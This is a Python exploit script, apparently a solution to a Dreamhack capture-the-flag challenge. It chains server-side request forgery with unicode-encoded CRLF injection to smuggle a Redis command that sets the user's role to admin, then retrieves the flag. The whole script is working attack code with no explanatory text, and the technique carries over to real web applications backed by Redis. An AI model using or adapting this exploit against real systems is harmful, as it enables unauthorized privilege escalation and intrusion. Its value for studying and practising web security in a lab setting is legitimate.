import requests
from urllib.parse import quote

url = 'http://host3.dreamhack.games:20796/'
s = requests.Session()

# login
res = s.post(f'{url}/login', data={
    'username': 'hacked',
    'password': 'hacked',
    'email': 'hacked@gmail.com'
})

assert res.status_code == 200
print('> Logged in')

# override session
redis_uid = 'HACKED'

def build_payload():
    crlf = "%C4%8D%C4%8A"

    payload = [
        f"SET user:{redis_uid}:role admin",
        "Host: redis:6379"
    ]

    payload = crlf.join(quote(l) for l in payload)

    return f"http://127.0.0.1:8000/{crlf * 2}{payload}{crlf * 2}"

res = s.post(f'{url}/add', json={
    'key': 'profile',
    'value': {
        'url': build_payload(),
        'isRender': True
    }
})

assert res.json()['c'] == 0
print("> Overrode user.profile")

res = s.post(f'{url}/add', data={
    'key': 'uid',
    'value': redis_uid
})

assert res.json()['c'] == 0
print("> Overrode user.uid")

# trigger ssrf
res = s.get(url)

assert res.status_code == 200
print("> Triggered SSRF")

# get flag
res = s.get(f'{url}/flag')
print('Flag:', res.text)